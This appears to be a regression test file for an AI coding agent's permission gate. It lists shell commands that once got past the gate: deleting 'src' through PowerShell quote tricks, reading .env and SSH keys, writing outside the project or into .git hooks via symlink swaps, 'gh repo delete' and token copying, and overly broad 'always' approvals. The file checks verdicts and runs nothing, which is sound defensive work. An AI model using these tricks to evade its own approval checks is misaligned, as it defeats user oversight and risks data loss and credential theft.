/**
 * Ways around the permission gate that were open once, found by hand on 25 December 2026. No command in here is ever run: only the gate's verdict is looked at.
 * Found a new one? Add it here first, see it fail, then close it.
 */
import { mkdirSync, mkdtempSync, readdirSync, renameSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import type { EventBody } from '@app/shared'
import { judge } from '../../src/agent/command.ts'
import type { ShellKind } from '../../src/agent/lines.ts'
import { rule, weigh } from '../../src/agent/gate.ts'
import { Hands } from '../../src/agent/hands.ts'
import { isSecret, Place } from '../../src/agent/place.ts'
import type { Rules } from '../../src/agent/rules.ts'
import { openUndo } from '../../src/undo/index.ts'

let base: string
/** A project with a link to the outside. `secrets` also has files with passwords, `built` has one in build/. */
let plain: Place, secrets: Place, built: Place
beforeAll(() => {
  base = mkdtempSync(path.join(tmpdir(), 'holes-'))
  mkdirSync(path.join(base, 'other'))
  writeFileSync(path.join(base, 'other', 'note.txt'), 'x')
  const make = (name: string, files: string[]): Place => {
    const at = path.join(base, name)
    for (const f of ['src/a.ts', '.git/HEAD', ...files]) { mkdirSync(path.dirname(path.join(at, f)), { recursive: true }); writeFileSync(path.join(at, f), 'x') }
    symlinkSync(path.join(base, 'other'), path.join(at, 'way-out'), 'junction')
    return new Place(at)
  }
  plain = make('plain', [])
  secrets = make('secrets', ['packages/web/.env', 'server.pem'])
  built = make('built', ['build/.env'])
})
afterAll(() => rmSync(base, { recursive: true, force: true }))

/** Only Windows drops a dot at the end of a name. Elsewhere `.git.` is another folder. */
const WINDOWS = process.platform === 'win32'
const verdict = (command: string, place: Place, kind: ShellKind): string => { const v = judge(command, kind, place); return v.risk === 'risky' ? (v.runs ? 'runs' : 'ask') : v.risk }
const list = (kind: ShellKind, place: () => Place, commands: string[], want = 'ask'): void => { for (const c of commands) it(JSON.stringify(c), () => expect(verdict(c, place(), kind)).toBe(want)) }

describe('runs code of the project or another program without a question', () => {
  list('bash', () => plain, ['npm run -s deploy'])
  list('bash', () => plain, ['npm run --silent build'], 'runs')
  list('bash', () => plain, ['git grep -nOsh x', 'git grep --ope=sh x'])
  // Each file alone is a harmless change. Together they are a git folder of its own, whose settings name a program that `git status` starts.
  it('git settings in a folder that isn\'t called .git', () => {
    for (const c of ['git status', 'cd src && git status']) expect(verdict(c, plain, 'bash'), c).toBe('read')
    const at = path.join(base, 'plain', 'src')
    writeFileSync(path.join(at, 'HEAD'), 'ref: refs/heads/main')
    try {
      expect(verdict('cd src && git status', plain, 'bash')).toBe('ask')
      expect(verdict('git status', plain, 'bash')).toBe('read')
    } finally { rmSync(path.join(at, 'HEAD')) }
    // All in one line, before the files are there.
    expect(verdict('cd src && cp -r a b; git status', plain, 'bash')).toBe('ask')
  })
  list('bash', () => plain, ['git init --templ=src'])
})

describe('PowerShell reads the line differently, so a deletion counts as reading', () => {
  list('powershell', () => plain, ['echo "a\u201d ; rm -r src ; echo \u201cb"', "echo 'a\u2019 ; rm -r src ; echo \u2018b'", "whoami --% '\nrm -r src #'"])
})

describe('writes outside the folder or into .git without a question', () => {
  list('bash', () => plain, [
    'cd missing; echo x > ../other/note.txt', 'false && cd src; echo x > ../other/note.txt', 'sl src; echo x > ../other/note.txt', 'cd src | tee ../other/note.txt',
    'cp src/a.ts s*/../../other/', 'echo x > s*/../../other/note.txt', 'cp src/a.ts s*/../.git/hooks/', 'cd w* && echo x > made', 'cp -vt../other src/a.ts', 'mv -vt/c/Temp src/a.ts',
  ])
  list('powershell', () => plain, ['cd missing; sc ..\\other\\note.txt x', 'sc s*\\..\\..\\other\\note.txt x', "copy 'src\\a.ts'..\\other\\x.ts", 'copy src\\a.ts\u00a0..\\other\\x.ts', ...(WINDOWS ? ['sc .git.\\config x'] : []), 'ls > /dev/null'])
  // The user is asked about a file in the folder. While the question is open, its folder becomes a link to somewhere else.
  it('a folder that becomes a link while the question is open', async () => {
    const at = path.join(base, 'swap'), out = path.join(base, 'swapped-out')
    mkdirSync(path.join(at, 'dir'), { recursive: true }); mkdirSync(out)
    const events: EventBody[] = []
    const place = new Place(at)
    const hands = new Hands({
      sessionId: 's', messageId: 'm', place, shell: { kind: 'bash', program: 'not used' }, rules: { of: () => new Set(), add: () => {} } as unknown as Rules, undo: await openUndo(path.join(base, 'undo')),
      signal: new AbortController().signal, level: () => 'ask-always', max: 10_000, seen: new Map(), say: () => {}, help: () => Promise.reject(new Error('not here')),
      write: (e) => { events.push(e) },
    })
    const done = hands.use({ id: 'c', tool: 'write_file', input: JSON.stringify({ path: 'dir/new.txt', text: 'x' }) } as Parameters<Hands['use']>[0], 1)
    if (!events.some((e) => e.type === 'tool.asked' && e.needsYou)) return // it wasn't asked: the test itself is wrong, and `fails` says so
    renameSync(path.join(at, 'dir'), path.join(at, 'old'))
    symlinkSync(out, path.join(at, 'dir'), 'junction')
    hands.answer('c', 'once')
    await done
    expect(readdirSync(out)).toEqual([])
  })
})

describe('changes files or loses work, but counts as less', () => {
  list('bash', () => plain, ['sort -Mosrc/a.ts src/a.ts'])
  list('bash', () => plain, ['git branch --forc keep HEAD'])
})

describe('reads files with passwords without a question', () => {
  list('bash', () => secrets, [
    'grep -ie= packages/web/.env', 'grep --regex== packages/web/.env', 'grep -- -x packages/web/.env', 'grep -d recurse KEY .', 'grep --recur KEY .', 'diff -rN packages src',
    'git grep --no-index KEY', 'git grep --untracked KEY', 'git diff --no-index packages src', 'rg KEY',
  ])
  list('bash', () => built, ['grep -r KEY build'])
  list('powershell', () => secrets, ['gci -r | sls KEY -Context 2', 'gci -r | gc -Tail 100', 'gci packages\\web | copy -Destination x.txt'])
  it('a search in a folder with more names than are looked at', () => {
    const at = path.join(base, 'many')
    mkdirSync(path.join(at, 'a'), { recursive: true }); mkdirSync(path.join(at, 'z'))
    for (let i = 0; i < 5_000; i++) writeFileSync(path.join(at, 'a', `f${i}`), '')
    writeFileSync(path.join(at, 'z', 'server.pem'), 'x')
    expect(verdict('grep -r KEY .', new Place(at), 'bash')).toBe('ask')
  })
  for (const f of ['prod.env', '.env-prod', '.env~', '.envrc', 'id_rsa.bak', 'server.key.old', '.pgpass', '.docker/config.json', 'service-account.json', 'token.txt', '.vault-token', 'terraform.tfvars', '.yarnrc.yml']) it(`the name ${f}`, () => expect(isSecret(f)).toBe(true))
  // The address of a remote often holds a token.
  it('read_file .git/config', () => expect(weigh({ tool: 'read_file', path: '.git/config' }, plain, 'bash').risk).toBe('risky'))
})

describe('reads outside the folder without a question', () => {
  list('bash', () => plain, [
    'cd missing; cat ../other/note.txt', 'cd src | cat ../other/note.txt', 'cat s*/../../other/note.txt', 'cat w*/note.txt', 'cd w*; cat note.txt', 'grep -ie= ../other/note.txt', 'grep -vf ../other/note.txt src/a.ts',
    'grep -R KEY .', 'rg -L KEY', 'rg --follow KEY',
  ])
  list('powershell', () => plain, ["sls 'x'..\\other\\note.txt", 'sls x\u00a0..\\other\\note.txt', ...(WINDOWS ? ['gc way-out.\\note.txt'] : []), 'gc s*\\..\\..\\other\\note.txt'])
})

describe('"always" covers more than was asked', () => {
  /** After "always" for the first, the second must still be asked. */
  const after = (first: string, second: string): void => it(`${first}, then ${second}`, () => {
    const keys = judge(first, 'bash', plain).keys
    if (!keys?.length) return
    expect(rule('ask-risky', judge(second, 'bash', plain), new Set(keys))).toBe('ask')
  })
  after('npm run dev', 'npm run dev -- --host')
  after('python -m http.server --bind 127.0.0.1', 'python -m http.server')
  after('make build', 'make build deploy')
  after('go run .', 'go run example.com/x@latest')
  after('uv run python src/a.py', 'uv run python -c "anything"')
  after('uv run --with a b', 'uv run --with c d')
  after('deno run -A src/a.ts', 'deno run -A src/b.ts')
  after('java -cp . A', 'java -cp . B')
  after('make -f src/a.mk test', 'make -f src/a.mk clean')
  after('node a.js', 'cd src && node a.js')
  after('npm test', 'cd src && npm test')
  after('npm install', 'npm install some-package')
  after('pip install a', 'python -m pip download b')
})

/** Against the reader that knows only harmless options. Closed on the same day. */
describe('second round', () => {
  /** `linked` has links that stay inside, as npm workspaces make them, and one folder with a link to the outside. */
  let linked: Place, keys: Place
  beforeAll(() => {
    const make = (name: string, files: string[], links: [string, string][]): Place => {
      const at = path.join(base, name)
      for (const f of ['src/a.ts', '.git/HEAD', ...files]) { mkdirSync(path.dirname(path.join(at, f)), { recursive: true }); writeFileSync(path.join(at, f), 'x') }
      for (const [from, to] of links) symlinkSync(path.join(at, to), path.join(at, from), 'junction')
      return new Place(at)
    }
    linked = make('linked', ['a/b/x', 'shared/x', 'deep/x/y/z', 'd/y'], [['in', 'a/b'], ['deep/x/y/l', 'shared'], ['d/out', '../other']])
    keys = make('keys', ['packages/web/.env', 'server.pem', 'store/server.pem', '.github/server.key', '.docker/config.json', 'id_ed25519'], [])
  })
  const open = (kind: ShellKind, place: () => Place, commands: string[]): void => { for (const c of commands) it(JSON.stringify(c), () => expect(verdict(c, place(), kind)).toBe('ask')) }

  describe('starts a program', () => {
    open('bash', () => plain, ['printf -v PATH %s ./src; ls', "printf -v 'a[$(date)]' 1"])
    // yarn starts the file named in .yarnrc, and rustup the toolchain named in rust-toolchain.toml. Both can be written without a question.
    for (const [file, command] of [['.yarnrc', 'yarn --version'], ['rust-toolchain.toml', 'cargo --version']] as const) it(`${file}, then ${command}`, () => {
      expect(verdict(command, plain, 'bash')).toBe('runs')
    })
  })
  describe('writes outside the folder, into .git, or over every file', () => {
    open('powershell', () => plain, [
      'sc "..$\u00e9\\Other\\note.txt" x', 'sc "..$^\\Other\\note.txt" x', 'gci -r -force src | sc -Value x', 'gci -force | sc -Value x', 'gcm ..\\Other\\note.txt | sc -Value x', 'copy "-ea" ..\\Other\\x.txt', "echo x > '.gi[t]\\config'",
    ])
    open('powershell', () => linked, ['cd in; sc ..\\..\\Other\\note.txt x'])
    open('bash', () => linked, ['echo x > deep/x/y/l/../../other/note.txt', 'mv d p && echo x > p/out/x', 'cp src/a.ts [d\\]b]/out/'])
    open('bash', () => plain, ['git init tpl && cp -r tpl/. .'])
  })
  describe('reads outside the folder', () => {
    open('powershell', () => plain, ['gc "..$\u00e9\\Other\\note.txt"', 'gc "..$^\\Other\\note.txt"', 'gcm ..\\Other\\note.txt | gc', 'gcm node | gc -Tail 1'])
    open('powershell', () => linked, ['cd in; gc ..\\..\\Other\\note.txt'])
    open('bash', () => plain, ['cat [w\\]b]ay-out/note.txt'])
    open('bash', () => linked, ['cat deep/x/y/l/../../other/note.txt', 'mv d p && cat p/out/note.txt'])
  })
  describe('reads files with passwords', () => {
    open('powershell', () => keys, ['gc "packages\\web\\.env$\u00e9"', 'gcm .\\packages\\web\\.env | gc'])
    open('bash', () => keys, [
      'cat "id_ed2551$[9]"', 'cat [s\\]b]erver.pem', 'cat [s"]"b]erver.pem', "grep -r --include='[.]env' KEY .", "grep -r --include='server\\.pem' KEY .", "rg -g '*.{pem,ts}' KEY", 'rg -g .env KEY', 'rg KEY .github',
      'cp -r store d && cat d/*', 'cp -r store d; grep -r KEY d', 'mv store d && cat d/*', 'mv .docker d',
    ])
    it('git grep in a folder that is too large to look through', () => {
      const large = Object.assign(new Place(plain.root), { scan: () => ({ secrets: [], links: false, whole: false }) })
      expect(verdict('git grep KEY', large, 'bash')).toBe('ask')
    })
    it('git add -A && git diff --cached, with a file git doesn\'t know yet', () => {
      const fresh = Object.assign(new Place(keys.root), { tracked: () => [] })
      expect(verdict('git add -A && git diff --cached', fresh, 'bash')).toBe('ask')
    })
  })
  describe('"always" covers more than was asked', () => {
    const after = (first: string, second: string): void => it(`${first}, then ${second}`, () => {
      const known = judge(first, 'bash', plain).keys
      if (!known?.length) return
      expect(rule('ask-risky', judge(second, 'bash', plain), new Set(known))).toBe('ask')
    })
    after('npm test', './npm test')
    after('make test', './make test')
    after('yarn run rimraf dist', 'yarn run rimraf src')
    after('go test', 'go test -exec "rm -r src" ./...')
    after('node a.js', 'node a.js --wipe')
    after('git commit -m x', 'git commit --amend --no-verify -m x')
  })
})

// More of these in test/accounts/accounts.test.ts, where the whole way of a call is tried.
describe('reaches an account of the user as if it were code of the project, or shows a key', () => {
  const account = (command: string, kind: ShellKind = 'bash'): boolean => { const v = judge(command, kind, plain); return (v.never !== undefined || !!v.account?.length) && !v.runs && v.keys === null }
  for (const c of ['echo "gh repo delete x" > s.sh && bash s.sh', 'git push & npm test', 'cmd /c "git push --force"', 'npx --yes gh-pages -d dist', 'env GH_TOKEN=x gh api -X PUT repos/a/b/collaborators/stranger', 'gh auth token | clip', 'git -c credential.helper=x push', 'gh repo create "x; echo y" --public']) it(JSON.stringify(c), () => expect(account(c)).toBe(true))
  it('a rule for always doesn\'t cover it', () => { const v = judge('npm test && git push', 'bash', plain); expect(rule('ask-risky', v, new Set(['npm test', 'git push', 'npm test && git push']))).toBe('ask') })
})
